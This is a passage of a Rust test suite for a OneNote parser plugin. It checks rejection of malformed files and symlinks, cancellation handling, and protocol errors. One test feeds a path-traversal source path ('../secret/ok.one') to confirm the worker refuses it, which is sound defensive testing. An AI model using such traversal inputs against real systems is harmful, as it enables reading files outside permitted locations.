        json!({"type": "input", "input_id": "i4", "staged_path": bad_foot_path, "metadata": {"source_path": "a/bad_foot.one"}}),
        json!({"type": "input", "input_id": "i5", "staged_path": bad_fds_path, "metadata": {"source_path": "OneNoteOfflineCache_Files/bad_fds.bin"}}),
        json!({"type": "finish"}),
    ]);

    for id in ["i1", "i2", "i3", "i4", "i5"] {
        let err = frames
            .iter()
            .find(|f| f["type"] == "error" && f["input_id"] == id)
            .unwrap_or_else(|| panic!("expected error frame for {id}"));
        assert_eq!(err["code"], "MALFORMED_ONENOTE", "unexpected code for {id}");
    }
}

#[cfg(unix)]
#[test]
fn rejects_symlink_inputs() {
    use std::os::unix::fs::symlink;

    let dir = tempdir().unwrap();
    let (section_bytes, _, _, _) = build_rich_synthetic_section();
    let real_path = dir.path().join("real.one");
    let link_path = dir.path().join("link.one");
    fs::write(&real_path, &section_bytes).unwrap();
    symlink(&real_path, &link_path).unwrap();

    let (frames, _, _) = run_worker(&[
        json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "r-sym", "config": {}}),
        json!({
            "type": "input",
            "input_id": "sym-1",
            "staged_path": link_path,
            "metadata": {"source_path": "notebooks/link.one"}
        }),
        json!({"type": "finish"}),
    ]);

    let err = frames.iter().find(|f| f["type"] == "error").unwrap();
    assert_eq!(err["code"], "INPUT_LIMIT");
}

#[test]
fn cancellation_aborts_cleanly_in_library_and_protocol() {
    let dir = tempdir().unwrap();
    let (section_bytes, _, _, _) = build_rich_synthetic_section();
    let path = dir.path().join("cancel.one");
    fs::write(&path, &section_bytes).unwrap();

    // 1. Library-level cancellation
    let cancelled = Arc::new(AtomicBool::new(true));
    let mut meta = Map::new();
    meta.insert("source_path".into(), json!("notebooks/cancel.one"));
    let input = InputMessage {
        input_id: "c-1".into(),
        object_id: None,
        staged_path: path.clone(),
        companions: vec![],
        metadata: meta,
    };
    let mut sink = CollectingSink::default();
    let err = parse_input(&input, &ParserConfig::default(), cancelled, &mut sink).unwrap_err();
    assert!(matches!(err, PluginError::Cancelled));
    assert_eq!(err.code(), "CANCELLED");

    // 2. Protocol-level cancel command before input
    let (frames, _, _) = run_worker(&[
        json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "r-can", "config": {}}),
        json!({"type": "cancel"}),
        json!({
            "type": "input",
            "input_id": "c-2",
            "staged_path": path,
            "metadata": {"source_path": "notebooks/cancel.one"}
        }),
        json!({"type": "finish"}),
    ]);
    let err_frame = frames
        .iter()
        .find(|f| f["type"] == "error" && f["input_id"] == "c-2")
        .unwrap();
    assert_eq!(err_frame["code"], "CANCELLED");
    let complete = frames
        .iter()
        .find(|f| f["type"] == "complete" && f["input_id"] == "c-2")
        .unwrap();
    assert_eq!(complete["stats"]["cancelled"], true);
}

#[test]
fn protocol_error_handling_for_bad_version_config_and_path_traversal() {
    let dir = tempdir().unwrap();
    let (section_bytes, _, _, _) = build_rich_synthetic_section();
    let path = dir.path().join("ok.one");
    fs::write(&path, &section_bytes).unwrap();

    // Unsupported protocol + input before valid start + path traversal after valid start.
    let (frames, _, _) = run_worker(&[
        json!({"type": "start", "protocol": "martyrdom.plugin/v999", "run_id": "r0", "config": {}}),
        json!({"type": "input", "input_id": "pre-start", "staged_path": path, "metadata": {"source_path": "a/ok.one"}}),
        json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "r1", "config": {"unknown": true}}),
        json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "r2", "config": {}}),
        json!({"type": "input", "input_id": "trav", "staged_path": path, "metadata": {"source_path": "../secret/ok.one"}}),
        json!({"type": "finish"}),
    ]);

    assert_eq!(frames[0]["type"], "error");
    assert_eq!(frames[0]["code"], "PROTOCOL_ERROR");
    assert_eq!(frames[1]["type"], "error");
    assert_eq!(frames[1]["code"], "INVALID_CONFIG");
    assert_eq!(frames[2]["type"], "error");
    assert_eq!(frames[2]["code"], "INVALID_CONFIG");
    assert_eq!(frames[3]["type"], "ready");
    let trav_err = frames
        .iter()
        .find(|f| f["type"] == "error" && f["input_id"] == "trav")
        .unwrap();
    assert_eq!(trav_err["code"], "INVALID_CONTEXT");

    // Ensure AtomicBool Ordering import stays exercised.
    let flag = AtomicBool::new(false);
    flag.store(true, Ordering::Relaxed);
    assert!(flag.load(Ordering::Relaxed));
}
